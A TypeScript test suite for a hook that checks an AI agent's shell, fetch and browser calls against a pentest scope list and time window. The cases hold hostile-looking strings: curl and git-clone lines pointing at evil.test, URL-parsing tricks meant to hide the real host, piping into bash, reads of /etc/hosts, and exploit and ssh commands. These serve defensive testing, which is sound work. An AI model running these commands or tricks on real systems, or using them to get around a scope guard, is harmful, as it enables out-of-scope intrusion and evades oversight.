    "ssh app.client.test",
    "mytool evil.test",
    "amass enum -d evil.test",
    "git push o",
    "curl \"https://app.client.test/?next=https://evil.test/\"",
    "sqlmap --some-new-option evil.test -u https://app.client.test/",
    "nohup sh -c 'sleep 86400; nmap app.client.test' &",
  ];
  for (const line of past) assert.equal(outsideScope(line, known), null, `passes today: ${JSON.stringify(line)}`);
  // On a host limited to ports.
  const ported = readScope(["app.client.test:8093", "10.20.0.5:443", "10.20.0.9:53"]);
  for (const line of ["nmap -Pn -sU -p 53 10.20.0.9"]) assert.equal(outsideScope(line, ported), null, `passes today: ${JSON.stringify(line)}`);
  const wrong: string[] = [
    "mail -s report you@example.com",
    "sudo rm 203.0.113.9.log",
    "sudo git stash show stash@{0}",
    "sudo git config user.email dev@example.com",
    "sudo flask run --host=0.0.0.0",
    "env X=1 git reset HEAD@{1}",
    "less scan-203.0.113.9.txt",
    "sed -i 's/203.0.113.9/198.51.100.7/' hosts.txt",
    "sudo vim notes.txt:5",
    "bash -c \"curl https://a\\\"\\\"pp.client.test/\"",
    "node server.js --host 0.0.0.0",
    "npx vite --host 0.0.0.0",
    "node -e \"require('http').createServer().listen(8080)\"",
    "echo \"${PS1@P}\"",
    "pip install pkg==1.2.3.4",
    "mytool -v1.2.3.4",
    "nmap --some-new-option 0 app.client.test",
    "docker pull img:1.2.3.4",
    "npm i pkg@1.2.3.4",
    "tar xf foo-1.2.3.4.tar.gz",
    "cargo test dead::beef",
    "echo https://evil.test | cat",
    "echo https://evil.test > notes.txt && git add notes.txt",
    "git log --grep https://evil.test",
    "ssh-keygen -R 203.0.113.9",
    "ls /dev/$DISK",
  ];
  for (const line of wrong) assert.notEqual(outsideScope(line, known), null, `refused today: ${JSON.stringify(line)}`);
  for (const line of ["python3 exploit.py 10.20.0.5 443", "ping 10.20.0.5", "curl app.client.test"]) assert.equal(outsideScope(line, ported), R.portUnread, line);
});

test("THE SCOPE LIST: host names, wildcards, addresses and CIDR ranges; anything else is an error with the entry named, never a list that puts nothing or everything in scope", () => {
  const ok = readScope(["App.Client.Test", "*.client.test", "10.20.0.5", "10.20.0.0/16", "2001:db8::5", "[2001:db8::6]", "2001:db8:20::/48", "localhost"]);
  assert.deepEqual([[...ok.names], ok.under, ok.v4.length, ok.v6.length], [[["app.client.test", null], ["localhost", null]], [[".client.test", null]], 2, 3]);
  assert.equal([...ok.v4, ...ok.v6].every((entry) => entry[2] === null), true, "an entry with no port is not limited to ports");
  assert.deepEqual(readScope([]), { names: new Map(), under: [], v4: [], v6: [] });
  assert.equal(outsideScope("nmap 10.20.0.1", readScope([])), R.address, "an empty list puts nothing in scope");
  assert.equal(outsideScope("ls", readScope([])), null);
  const bad = (list: unknown, why: RegExp) => assert.throws(() => readScope(list), why, JSON.stringify(list));
  bad("app.client.test", /the scope is a list/);
  bad(undefined, /the scope is a list/);
  bad([5], /"?5"? is not a host name/);
  bad([""], /is not a host name/);
  bad(["app client.test"], /is not a host name/);
  bad(["https://app.client.test"], /is a URL: write the host name only/);
  bad(["app.*.test"], /with the star in front and nowhere else/);
  bad(["*client.test"], /with the star in front and nowhere else/);
  bad(["*"], /with the star in front and nowhere else/);
  bad(["*."], /with the star in front and nowhere else/);
  bad(["10.20.0.0/33"], /prefix length over 32/);
  bad(["2001:db8::/129"], /prefix length over 128/);
  bad(["10.20.0.5/16"], /a bit set after its prefix/);
  bad(["2001:db8::5/32"], /a bit set after its prefix/);
  bad(["10.20.0.0/x"], /prefix length that is not a number/);
  bad(["client.test/24"], /a range around something that is not an address/);
  bad(["010.20.0.1"], /four decimal parts with no leading zero/);
  bad(["10.20.1"], /four decimal parts with no leading zero/);
  bad(["2130706433"], /four decimal parts with no leading zero/);
  bad(["0x7f000001"], /four decimal parts with no leading zero/);
  bad(["10.20.0.1-20"], /is not a host name/); // a scanner's range is not an entry: write a CIDR range
  bad(["10.20.0.*"], /with the star in front and nowhere else/);
  bad(["аpp.client.test"], /is not a host name/);
  // WITH PORTS: one, a list, a range, after each kind of entry. An IPv6 address takes them in brackets.
  const p = readScope(["App.Client.Test:8093", "*.web.client.test:443", "10.20.0.5:443,8443", "10.20.0.0/16:8000-8100", "[2001:db8::5]:443", "[2001:db8:20::]/48:80,443", "[2001:db8:30::/48]:22", "app.client.test:9000-9002"]);
  assert.deepEqual([...p.names], [["app.client.test", [[8093, 8093], [9000, 9002]]]], "two entries for one name are kept as one, with the ports of both");
  assert.deepEqual(p.under, [[".web.client.test", [[443, 443]]]]);
  assert.deepEqual(p.v4.map((entry) => entry[2]), [[[443, 443], [8443, 8443]], [[8000, 8100]]]);
  assert.deepEqual(p.v6.map((entry) => entry[2]), [[[443, 443]], [[80, 80], [443, 443]], [[22, 22]]]);
  assert.deepEqual(readScope(["2001:db8::5"]).v6.map((entry) => entry[2]), [null], "an IPv6 address without brackets is an address, whatever its last group");
  const ports = /has ports this rule does not read: after the colon write numbers from 1 to 65535 and ranges/;
  for (const entry of ["app.client.test:", "app.client.test:http", "app.client.test:0", "app.client.test:65536", "app.client.test:080", "app.client.test:443,", "app.client.test:,443", "app.client.test:443-", "app.client.test:-443", "app.client.test:9000-8000", "app.client.test:443;8443", "app.client.test:443/tcp", "app.client.test:*", "10.20.0.5:443 ", "[2001:db8::5]:", "[2001:db8::5]:x", "10.20.0.0/16:1-70000"])
    bad([entry], entry.endsWith(" ") ? /is not a host name/ : ports);
  bad([":443"], /is not a host name/);
  bad(["[2001:db8::5]443"], /is not a host name/);
  bad(["app.client.test:443:8443"], /is not a host name/); // two colons and no brackets: not a host with ports
  bad(["app.client.test:T:443"], /is not a host name/);
  bad(["10.20.0.5/16:443"], /a bit set after its prefix/);
  // An entry limited to ports, and beside it an entry with no port that holds the same hosts: together they would
  // mean every port, which is almost always a mistake. An error, with both entries named, in either order.
  const pair = (list: string[], limited: string, every: string) =>
    assert.throws(() => readScope(list), (e: Error) => e.message === `the scope entry ${JSON.stringify(limited)} is limited to ports, and the entry ${JSON.stringify(every)} beside it puts every port of the same host in scope. Together they would mean every port: take one of the two out`, JSON.stringify(list));
  pair(["app.client.test:443", "app.client.test"], "app.client.test:443", "app.client.test");
  pair(["app.client.test", "APP.client.test:443"], "APP.client.test:443", "app.client.test");
  pair(["*.client.test", "app.client.test:443"], "app.client.test:443", "*.client.test");
  pair(["*.client.test", "*.web.client.test:443"], "*.web.client.test:443", "*.client.test");
  pair(["*.client.test:443", "*.client.test"], "*.client.test:443", "*.client.test");
  pair(["10.20.0.0/16", "10.20.0.5:443"], "10.20.0.5:443", "10.20.0.0/16");
  pair(["10.20.0.0/16:443", "10.0.0.0/8"], "10.20.0.0/16:443", "10.0.0.0/8");
  pair(["[2001:db8::5]:443", "2001:db8::/32"], "[2001:db8::5]:443", "2001:db8::/32");
  // Not that pair: the entry with no port holds only a part of the other's hosts, or other hosts. It then puts
  // every port of ITS hosts in scope, and the rest keep their ports.
  const part = readScope(["10.20.0.0/16:443", "10.20.3.0/24", "*.client.test:443", "client.test", "app.client.test:8093", "x.app.client.test"]);
  assert.equal(outsideScope("curl http://10.20.3.9:8080/", part), null);
  assert.equal(outsideScope("curl http://10.20.4.9:8080/", part), R.port);
  assert.equal(outsideScope("curl http://client.test:8080/", part), null);
  assert.equal(outsideScope("curl http://a.client.test:8080/", part), R.port);
});

test("every reason is one of a fixed set of sentences, and none of them holds a word of the command", () => {
  const all = Object.values(R);
  assert.equal(new Set(all).size, all.length);
  assert.equal(all.length, 18);
  const seen = new Set<string>();
  const lines = ["nmap SECRETHOST.test", "nmap 192.0.2.77", "nmap 192.0.2.0/24", `nmap ${D}SECRETVAR`, "nmap -iL SECRETFILE.txt", "nmap -iR 77", `${D}SECRETPROG x`, `python3 -c "u.urlopen(SECRETCODE)"`, "ping 127.77", "curl -x -SECRET https://app.client.test/", "echo SECRET | bash", `SECRET=1; SECRET=2; SECRET=3; SECRET=4; SECRET=77; echo ${D}SECRET`];
  for (const line of lines) {
    const why = outsideScope(line, scope)!;
    assert.ok(all.includes(why as never), `${line}: ${why}`);
    assert.equal(/SECRET|77/.test(why), false);
    seen.add(why);
  }
  seen.add(outsideScope(5, scope)!);
  assert.equal(seen.size, 12, "each sentence a shell command can be marked with is given by one of these lines");
  // The thirteenth is for a URL: every value in a URL's place that is not a URL with a readable host.
  for (const value of ["https://SECRETHOST.test\\@app.client.test/", "file:///SECRET/77", 77, null, ""]) assert.equal(outsideScopeUrl(value, scope), R.url);
  for (const value of ["https://SECRETHOST.test/77", "http://192.0.2.77/SECRET"]) {
    const why = outsideScopeUrl(value, scope)!;
    assert.ok(why === R.host || why === R.address);
    assert.equal(/SECRET|77/.test(why), false);
  }
  // Three more are for a host that the list limits to ports. A list with no port in it never gives them.
  const narrow = readScope(["secrethost.test:8077"]);
  for (const [line, why] of [["curl http://SECRETHOST.test:8078/SECRET", R.port], ["ping SECRETHOST.test", R.portUnread], ["nmap -Pn SECRETHOST.test", R.portsAll]]) {
    assert.equal(outsideScope(line, narrow), why, line);
    assert.equal(/SECRET|77|78/i.test(why), false);
    seen.add(why);
  }
  // Two more are for a rule with a window of time. A rule with no window never gives them.
  const w = readWindow("2026-12-14T08:00Z", "2026-12-20T18:00Z")!;
  for (const [at, why] of [["2026-12-01T00:00:00Z", R.windowNotBegun], ["2026-12-21T00:00:00Z", R.windowEnded]]) {
    assert.equal(outsideWindow(w, new Date(at)), why);
    assert.equal(/\d/.test(why), false, "no date is in the sentence");
    seen.add(why);
  }
  assert.deepEqual([...seen, R.url].sort(), [...all].sort(), "every sentence of the set is given by a line above");
  // The reader failing on a text is a mark, not an error.
  assert.equal(outsideScope("nmap " + "$(".repeat(5000), scope) !== null, true);
});

test("A URL A TOOL IS GIVEN: a host in scope passes; a host outside is marked; the host is what stands after the last @; and a value from which no host can be read is marked, never let through", () => {
  const inside = (value: unknown) => assert.equal(outsideScopeUrl(value, scope), null, `let through: ${JSON.stringify(value)}`);
  const outside = (value: unknown, why: string) => assert.equal(outsideScopeUrl(value, scope), why, `marked: ${JSON.stringify(value)}`);
  for (const url of [
    "https://app.client.test/login", "http://APP.Client.Test:8080/a?b=1#c", "HTTPS://APP.CLIENT.TEST./", "https://api.staging.client.test/", "http://10.20.3.4/", "http://198.51.100.7:8443/x",
    "http://[2001:db8:20::5]:8080/", "https://[::ffff:10.20.0.5]/", "https://user:pw@app.client.test/", "ftp://app.client.test/file", "app.client.test/x", "app.client.test:8443",
    "https://app.client.test/?next=https://evil.test/", // what stands after the host is not read: where the page leads next is not seen
  ]) inside(url);
  outside("https://evil.test/", R.host);
  outside("http://192.0.2.10/", R.address);
  outside("http://[2001:db8:21::5]/", R.address);
  outside("https://client.test/", R.host); // the wildcard's own name is not under it
  outside("https://evilclient.test/", R.host);
  outside("https://app.client.test.evil.test/", R.host);
  outside("http://127.0.0.1:8080/", R.address); // nothing is in scope that is not listed
  outside("http://localhost:8080/", R.host);
  // The tricks with a URL.
  outside("https://app.client.test@evil.test/", R.host);
  outside("https://app.client.test:443@evil.test/", R.host);
  outside("https://evil.test#@app.client.test/", R.host);
  outside("https://evil.test?@app.client.test/", R.host);
  outside("https://evil.test/@app.client.test", R.host);
  outside("evil.test/app.client.test", R.host);
  // No host that can be read: marked, each with the one sentence for a URL.
  for (const value of [
    "", " https://app.client.test/", "https://app.client.test/ ", "https://app.client.test/\n", "https://app.client.test\t.evil.test/", "https://app.client.test/\u0000", // a space, a line break or a control character anywhere
    "file:///etc/hosts", "//evil.test/x", "http:///evil.test/", "/local/path", "javascript:fetch('https://app.client.test/')", // no host
    "https://evil.test\\@app.client.test/", "http:\\\\evil.test", // a backslash: programs disagree where the host ends
    "https://app.client.test%2eevil.test/", "https://аpp.client.test/", "https://app.client.test:443:80/", "https://[2001:db8:20::5]evil.test/", // a percent sign, another alphabet, two ports, text after a bracket
    "http://0x7f.1/", "http://2130706433/", "http://127.1/", "http://010.20.0.1/", // an address in a form this rule does not read
    `https://${D}HOST/`, "https://*.staging.client.test/", "https://app[1-3].client.test/", // nothing fills these in: they are not a host
    "10.20.0.0/16", "10.20.3.1-20", "10.20.3.1-10.20.3.9", // a range is not a host
    5, null, undefined, true, { url: "https://app.client.test/" }, [], [5], ["https://app.client.test/", ""],
  ]) outside(value, R.url);
  // A list of URLs: every one of them must be inside.
  inside(["https://app.client.test/", "http://10.20.0.9/"]);
  outside(["https://app.client.test/", "https://evil.test/"], R.host);
  // An empty scope puts nothing in scope.
  assert.equal(outsideScopeUrl("https://app.client.test/", readScope([])), R.host);
});

// ── the rule in a config ──────────────────────────────────────────────────────────────────────────────────────────

test("`outsideScope: [...]` in a rule: it marks a call that names a host outside the list or one that cannot be read, lets through a call that names none, and a mistyped one is an error, never a rule that marks nothing", () => {
  const rule: ToolRule = { tool: "Bash", kind: "destructive", decision: "refuse", target: { field: "command" }, when: { field: "command", outsideScope: SCOPE } };
  const f = ruleFinder([rule]);
  assert.equal(f.find("Bash", { command: "ls -la" }), undefined);
  assert.equal(f.find("Bash", { command: "nmap -sV app.client.test" }), undefined);
  assert.equal(f.find("Bash", { command: "nmap -sV evil.test" }), rule);
  assert.equal(f.find("Bash", { command: `nmap ${D}T` }), rule);
  // No command, or one that is not text: it cannot be known to stay inside the scope, so it is marked.
  assert.equal(f.find("Bash", {}), rule);
  assert.equal(f.find("Bash", { command: ["nmap"] }), rule);
  assert.equal(f.find("Bash", undefined), rule);
  assert.equal(f.find("Read", { command: "nmap evil.test" }), undefined, "a tool the rule does not name is not marked by it");
  // A script file is read when the caller gives the reader its text, and the rule is found with it.
  assert.equal(f.find("Bash", { command: "bash scan.sh" }, { file: (p) => (p === "scan.sh" ? "nmap 192.0.2.10" : null) }), rule);
  // The first rule whose condition holds decides: the scope rule in front, then the rest.
  const deletes: ToolRule = { tool: "Bash", kind: "destructive", label: "deletes files", target: { field: "command" }, when: { field: "command", shell: true, matches: "^rm(\\s|$)" } };
  const two = ruleFinder([rule, deletes]);
  assert.equal(two.find("Bash", { command: "rm -rf out; nmap evil.test" }), rule);
  assert.equal(two.find("Bash", { command: "rm -rf out; nmap app.client.test" }), deletes);
  assert.equal(two.find("Bash", { command: "nmap app.client.test" }), undefined);
  // A config that is wrong is an error when the rules are read, before any call is decided.
  const bad = (when: object, kind = "destructive") => () => ruleFinder([{ tool: "Bash", kind, when } as ToolRule]);
  assert.throws(bad({ field: "command", outsideScope: "app.client.test" }), /"when\.outsideScope" that cannot be read: the scope is a list/);
  assert.throws(bad({ field: "command", outsideScope: ["https://app.client.test"] }), /"when\.outsideScope" that cannot be read: the scope entry "https:\/\/app\.client\.test" is a URL/);
  assert.throws(bad({ field: "command", outsideScope: ["10.20.0.5/16"] }), /a bit set after its prefix/);
  assert.throws(bad({ outsideScope: SCOPE }), /"when" without "field"/);
  assert.throws(bad({ field: "command", outsideScope: SCOPE, matches: "^nmap" }), /beside "matches", "shell" or "ignoreQuoted"/);
  assert.throws(bad({ field: "command", outsideScope: SCOPE, shell: true }), /beside "matches", "shell" or "ignoreQuoted"/);
  assert.throws(bad({ field: "command", outsideScope: SCOPE, notReadOnly: true }), /"when\.notReadOnly" beside "outsideScope"/);
  assert.throws(bad({ field: "command", outsideScope: SCOPE }, "payment"), /is not of kind "destructive"/);
});

test("`url: true` beside `outsideScope`: the field is read as a URL, for WebFetch or for an MCP tool named in a rule; a value with no host is marked; a mistyped one is an error, never a rule that reads a URL as a command", () => {
  const fetch: ToolRule = { tool: "WebFetch", kind: "destructive", decision: "refuse", target: { field: "url" }, when: { field: "url", url: true, outsideScope: SCOPE } };
  const browser: ToolRule = { tool: "mcp__browser__navigate", kind: "destructive", decision: "refuse", label: "opens a URL that is not known to stay inside the scope", target: { field: "url" }, when: { field: "url", url: true, outsideScope: SCOPE } };
  const many: ToolRule = { tool: "mcp__crawler__fetch_all", kind: "destructive", decision: "refuse", when: { field: "pages[].url", url: true, outsideScope: SCOPE } };
  const f = ruleFinder([fetch, browser, many]);
  assert.equal(f.find("WebFetch", { url: "https://app.client.test/login", prompt: "summarise https://evil.test" }), undefined, "only the field the rule names is read");
  assert.equal(f.find("WebFetch", { url: "https://evil.test/", prompt: "x" }), fetch);
  assert.equal(f.find("WebFetch", { prompt: "x" }), fetch, "no URL: it cannot be known to stay inside the scope");
  assert.equal(f.find("WebFetch", undefined), fetch);
  assert.equal(f.find("WebFetch", { url: "ls -la" }), fetch, "a shell command in a URL's place is not a URL");
  assert.equal(f.find("mcp__browser__navigate", { url: "http://10.20.0.9/" }), undefined);
  assert.equal(f.find("mcp__browser__navigate", { url: "http://192.0.2.10/" }), browser);
  assert.equal(f.find("mcp__browser__click", { url: "http://192.0.2.10/" }), undefined, "an MCP tool no rule names is not checked");
  assert.equal(f.find("mcp__crawler__fetch_all", { pages: [{ url: "https://app.client.test/a" }, { url: "https://app.client.test/b" }] }), undefined);
  assert.equal(f.find("mcp__crawler__fetch_all", { pages: [{ url: "https://app.client.test/a" }, { url: "https://evil.test/b" }] }), many);
  // The reason, and the rule's name when the config gives it none.
  assert.deepEqual(actionFromCall(fetch, { url: "https://evil.test/x" }), { action: { kind: "destructive", amountCents: 0, target: "https://evil.test/x", label: OUTSIDE_SCOPE_URL_LABEL, because: R.host, ruleDecision: "refuse" } });
  assert.deepEqual(actionFromCall(browser, { url: "file:///etc/hosts" }), { action: { kind: "destructive", amountCents: 0, target: "file:///etc/hosts", label: browser.label, because: R.url, ruleDecision: "refuse" } });
  // The same text read the other way round: a rule without `url` reads its field as a shell command.
  const asCommand = ruleFinder([{ ...fetch, when: { field: "url", outsideScope: SCOPE } }]);
  assert.equal(asCommand.find("WebFetch", { url: "ls -la" }), undefined);
  // A config that is wrong is an error when the rules are read.
  const bad = (when: object) => () => ruleFinder([{ tool: "WebFetch", kind: "destructive", when } as ToolRule]);
  assert.throws(bad({ field: "url", url: "yes", outsideScope: SCOPE }), /"when\.url" that is not true/);
  assert.throws(bad({ field: "url", url: false, outsideScope: SCOPE }), /"when\.url" that is not true/);
  assert.throws(bad({ field: "url", url: true, matches: "^https" }), /"when\.url" without "outsideScope"/);
  assert.throws(bad({ field: "url", url: true, notReadOnly: true }), /"when\.url" without "outsideScope"/);
  assert.throws(bad({ field: "url", url: true, outsideScope: SCOPE, shell: true }), /beside "matches", "shell" or "ignoreQuoted"/);
  assert.throws(bad({ url: true, outsideScope: SCOPE }), /"when" without "field"/);
});

// ── the rules file, through the real hook command ───────────────────────────────────────────────────────────────

type Json = Record<string, any>;
test("A WINDOW OF TIME (`from`, `until`) beside the scope list: before it and after it every call of the rule's tool is marked, a command that names no host too; inside it the rule reads as it does with no window; the edges; and a date that is not a date and a time in UTC is an error when the rules are read", () => {
  // The dates it reads: a date and a time in UTC, with or without seconds.
  assert.equal(readWindow(undefined, undefined), null);
  assert.deepEqual(readWindow("2026-12-14T08:00Z", "2026-12-20T18:00:00Z"), { from: Date.UTC(2026, 11, 14, 8), until: Date.UTC(2026, 11, 20, 18) });
  assert.deepEqual(readWindow(undefined, "2026-12-20T18:00Z"), { from: null, until: Date.UTC(2026, 11, 20, 18) });
  assert.deepEqual(readWindow("2024-02-29T23:59:59Z", undefined), { from: Date.UTC(2024, 1, 29, 23, 59, 59), until: null });
  // What it does not read is an error, never a window that is open for ever or closed for ever: a date with no
  // time, a time with no zone, another zone, a fraction, lower case, a space, a day or an hour that does not exist,
  // a value that is not text.
  for (const bad of ["2026-12-20", "2026-12-20T18:00", "2026-12-20T18:00+02:00", "2026-12-20T18:00:00+00:00", "2026-12-20T18:00:00.000Z", "2026-12-20t18:00z", "2026-12-20 18:00Z", " 2026-12-20T18:00Z", "2026-12-20T18:00Z ", "2026-02-30T00:00Z", "2026-02-29T00:00Z", "2026-13-01T00:00Z", "2026-12-20T24:00Z", "2026-12-20T18:60Z", "2026-12-20T18:00:60Z", "20 December 2026", "tomorrow", "", "1797789600"]) {
    assert.throws(() => readWindow(undefined, bad), /^Error: "until" is .*, which is not a date and a time in UTC that this rule reads: write it like 2026-12-20T18:00Z/, bad);
    assert.throws(() => readWindow(bad, undefined), /^Error: "from" is /, bad);
  }
  for (const bad of [1797789600, null, true, ["2026-12-20T18:00Z"], {}]) assert.throws(() => readWindow(undefined, bad), /^Error: "until" is not text/);
  assert.throws(() => readWindow("2026-12-20T18:00Z", "2026-12-20T18:00:00Z"), /"until" is not later than "from"/);
  assert.throws(() => readWindow("2026-12-20T18:00Z", "2026-12-14T08:00Z"), /"until" is not later than "from"/);

  // Before, inside, at the edges, after. `from` is the first instant inside; `until` is the first instant outside.
  const w = readWindow("2026-12-14T08:00Z", "2026-12-20T18:00Z")!;
  const at = (iso: string) => outsideWindow(w, new Date(iso));
  assert.equal(at("2026-12-14T07:59:59.999Z"), R.windowNotBegun);
  assert.equal(at("2026-12-14T08:00:00.000Z"), null);
  assert.equal(at("2026-12-17T12:00:00.000Z"), null);
  assert.equal(at("2026-12-20T17:59:59.999Z"), null);
  assert.equal(at("2026-12-20T18:00:00.000Z"), R.windowEnded);
  assert.equal(at("2031-01-01T00:00:00.000Z"), R.windowEnded);
  assert.equal(at("1999-01-01T00:00:00.000Z"), R.windowNotBegun);
  assert.equal(outsideWindow(w, new Date(NaN)), R.windowEnded, "a time that cannot be read is outside");
  const open = readWindow(undefined, "2026-12-20T18:00Z")!;
  assert.equal(outsideWindow(open, new Date("1999-01-01T00:00:00Z")), null, "with no `from`, nothing is too early");
  assert.equal(outsideWindow(readWindow("2026-12-14T08:00Z", undefined)!, new Date("2099-01-01T00:00:00Z")), null, "with no `until`, nothing is too late");

  // In a rule. The time is the one the caller gives.
  const rule: ToolRule = { tool: "Bash", kind: "destructive", decision: "refuse", target: { field: "command" }, when: { field: "command", outsideScope: SCOPE, from: "2026-12-14T08:00Z", until: "2026-12-20T18:00Z" } };
  const fetch: ToolRule = { tool: "WebFetch", kind: "destructive", decision: "refuse", target: { field: "url" }, when: { field: "url", url: true, outsideScope: SCOPE, until: "2026-12-20T18:00Z" } };
  const f = ruleFinder([rule, fetch]);
  const because = (r: ToolRule, args: Json, iso: string) => (f.find(r.tool, args, undefined, new Date(iso)) === r ? (actionFromCall(r, args, undefined, new Date(iso)) as { action: { because?: string } }).action.because : null);
  const inside = "2026-12-17T12:00:00Z", before = "2026-12-14T07:59:59Z", edge = "2026-12-20T18:00:00Z", after = "2026-12-25T00:00:00Z";
  for (const command of ["ls -la", "nmap -sV app.client.test", "git status"]) {
    assert.equal(because(rule, { command }, inside), null, command);
    assert.equal(because(rule, { command }, before), R.windowNotBegun, command);
    assert.equal(because(rule, { command }, edge), R.windowEnded, command);
    assert.equal(because(rule, { command }, after), R.windowEnded, command);
  }
  // Inside the window the rule is the rule it was; outside it the window is the reason, whatever the command names.
  assert.equal(because(rule, { command: "nmap -sV evil.test" }, inside), R.host);
  assert.equal(because(rule, { command: "nmap -sV evil.test" }, after), R.windowEnded);
  assert.equal(because(rule, {}, inside), R.notText);
  assert.equal(because(rule, {}, after), R.windowEnded);
  assert.equal(because(fetch, { url: "https://app.client.test/" }, "1999-01-01T00:00:00Z"), null, "this rule has no `from`");
  assert.equal(because(fetch, { url: "https://app.client.test/" }, inside), null);
  assert.equal(because(fetch, { url: "https://evil.test/" }, inside), R.host);
  assert.equal(because(fetch, { url: "https://app.client.test/" }, edge), R.windowEnded);
  assert.equal(f.find("Read", { file_path: "notes.md" }, undefined, new Date(after)), undefined, "a tool the rule does not name is not stopped by its window");
  // With no time given the rule reads this machine's clock.
  const past = ruleFinder([{ ...rule, when: { ...rule.when!, from: undefined, until: "2001-01-01T00:00Z" } } as ToolRule]);
  const future = ruleFinder([{ ...rule, when: { ...rule.when!, from: undefined, until: "9000-01-01T00:00Z" } } as ToolRule]);
  assert.notEqual(past.find("Bash", { command: "ls" }), undefined);
  assert.equal(future.find("Bash", { command: "ls" }), undefined);

  // The window is part of the rules, so it is in their fingerprint: a record shows which window its lines were
  // decided under, and moving the end gives another fingerprint.
  const policy = { mode: "auto", perActionLimitCents: 0, dailyLimitCents: 0, destructive: "review" };
  const print = (until?: string) => rulesFingerprint({ policy, tools: [{ ...rule, when: { field: "command", outsideScope: SCOPE, ...(until ? { until } : {}) } }] } as never);
  assert.notEqual(print("2026-12-20T18:00Z"), print("2026-12-21T18:00Z"));
  assert.notEqual(print("2026-12-20T18:00Z"), print(undefined));

  // A config that is wrong is an error when the rules are read, before any call is decided: a date this rule does
  // not read, a window that ends before it begins, a member with a mistyped name (never a rule with no end), and a
  // window on a rule that has no scope list.
  const bad = (when: object) => () => ruleFinder([{ tool: "Bash", kind: "destructive", when } as ToolRule]);
  assert.throws(bad({ field: "command", outsideScope: SCOPE, until: "2026-12-20" }), /The rule for "Bash" has a window of time that cannot be read: "until" is "2026-12-20", which is not a date and a time in UTC/);
  assert.throws(bad({ field: "command", outsideScope: SCOPE, until: "2026-12-20T18:00+02:00" }), /window of time that cannot be read/);
  assert.throws(bad({ field: "command", outsideScope: SCOPE, from: "next Monday" }), /window of time that cannot be read: "from" is "next Monday"/);
  assert.throws(bad({ field: "command", outsideScope: SCOPE, until: 1797789600 }), /"until" is not text/);
  assert.throws(bad({ field: "command", outsideScope: SCOPE, until: null }), /"until" is not text/);
  assert.throws(bad({ field: "command", outsideScope: SCOPE, from: "2026-12-20T18:00Z", until: "2026-12-14T08:00Z" }), /"until" is not later than "from"/);
  for (const name of ["untill", "Until", "to", "end", "expires", "notAfter", "window"]) assert.throws(bad({ field: "command", outsideScope: SCOPE, [name]: "2026-12-20T18:00Z" }), /a "when" with a member this rule does not read beside "outsideScope"/, name);
  assert.doesNotThrow(bad({ field: "command", outsideScope: SCOPE, _note: "the contract's dates", until: "2026-12-20T18:00Z" }), "a member that begins with _ is a note");
  assert.throws(bad({ field: "command", notReadOnly: true, until: "2026-12-20T18:00Z" }), /"when\.from" or "when\.until" without "outsideScope"/);
  assert.throws(bad({ field: "command", matches: "^rm", from: "2026-12-14T08:00Z" }), /"when\.from" or "when\.until" without "outsideScope"/);
});

const example = JSON.parse(readFileSync(new URL("../examples/pentest-scope/hook-config.json", import.meta.url), "utf8")) as { _about: string; policy: Json; tools: ToolRule[] };
const script = fileURLToPath(new URL("../scripts/agent-hook.ts", import.meta.url));
/** The rules file with a scope filled in, as a tester would: the list of the two rules that have one, and nothing else. */
const filled = (list: string[]) => ({ policy: example.policy, tools: example.tools.map((t) => (t.when?.outsideScope ? { ...t, when: { ...t.when, outsideScope: list } } : t)) });
/** The same, with an `until` on both rules that have a scope list. */
const filledWith = (until: string) => ({ policy: example.policy, tools: example.tools.map((t) => (t.when?.outsideScope ? { ...t, when: { ...t.when, outsideScope: ["app.client.test"], until } } : t)) });
function folder(rules: { policy: Json; tools: ToolRule[] }, extra: object = {}) {
  const dir = mkdtempSync(join(tmpdir(), "gate-scope-")), cfgAt = join(dir, "hook-config.json"), state = join(dir, "state");
  writeFileSync(cfgAt, JSON.stringify({ ...rules, state, ...extra }));
  const lines = (f: string): Json[] => {
    try {
      return readFileSync(join(state, f), "utf8").trim().split("\n").map((l) => JSON.parse(l));
    } catch {
      return [];
    }
  };
  let n = 0;
  const hook = (tool_name: string, tool_input: Json, config = cfgAt) => {
    const r = spawnSync(process.execPath, ["--disable-warning=ExperimentalWarning", script, config], { input: JSON.stringify({ session_id: "scope-session", hook_event_name: "PreToolUse", cwd: dir, permission_mode: "default", tool_name, tool_input, tool_use_id: `toolu_scope_${++n}` }), encoding: "utf8" });
    assert.deepEqual([r.status, r.stderr], [0, ""]);
    return r.stdout === "" ? null : (JSON.parse(r.stdout).hookSpecificOutput as { permissionDecision: string; permissionDecisionReason: string });
  };
  return { dir, state, cfgAt, lines, hook };
}
const LABEL = "runs a shell command that is not known to stay inside the scope";
const FETCH_LABEL = "fetches a URL that is not known to stay inside the scope";
const PASSES: [string, Json][] = [
  ["Bash", { command: "ls -la" }],
  ["Bash", { command: "nmap -sV -p 80,443 app.client.test" }],
  ["Bash", { command: "curl -s https://api.staging.client.test/health" }],
  ["Bash", { command: `grep -rn "SECRET-HOST-16.test" notes/` }],
  ["Bash", { command: `echo "next: https://SECRET-HOST-16.test/docs"` }],
  ["Bash", { command: `git commit -m "notes: see https://SECRET-HOST-16.test/advisory"` }],
  ["Bash", { command: `echo "to check: https://SECRET-HOST-16.test/login" >> notes.txt` }],
  ["WebFetch", { url: "https://app.client.test/SECRET-FETCH-16", prompt: "what does SECRET-FETCH-16.test say" }],
  ["WebFetch", { url: "http://198.51.100.20:8080/" }],
  ["WebSearch", { query: "SECRET-HOST-16.test advisory" }],
  ["mcp__browser__navigate", { url: "https://SECRET-HOST-16.test/" }],
  ["Read", { file_path: "/work/engagement/notes.md" }],
  ["Write", { file_path: "/work/engagement/findings.md", content: "x" }],
];
const REFUSED: [string, Json, string][] = [
  ["WebFetch", { url: "https://SECRET-FETCH-16.test/login", prompt: "SECRET-PROMPT-16" }, R.host],
  ["WebFetch", { url: "http://192.0.2.10/SECRET-FETCH-16" }, R.address],
  ["WebFetch", { url: "https://app.client.test@SECRET-FETCH-16.test/" }, R.host],
  ["WebFetch", { url: "file:///SECRET-FETCH-16/notes" }, R.url],
  ["WebFetch", { prompt: "SECRET-PROMPT-16" }, R.url],
  ["Bash", { command: "echo https://SECRET-HOST-16.test | xargs -n1 git clone" }, R.host],
  ["Bash", { command: "nmap -sV SECRET-HOST-16.test" }, R.host],
  ["Bash", { command: "curl -s http://192.0.2.10/SECRET-PATH-16" }, R.address],
  ["Bash", { command: "nmap 198.51.0.0/16" }, R.range],
  ["Bash", { command: `nmap ${D}SECRET_TARGET_16` }, R.variable],
  ["Bash", { command: "nmap -iL SECRET-TARGETS-16.txt" }, R.fromFile],
  ["Bash", { command: "ssh admin@SECRET-HOST-16.test" }, R.host],
];
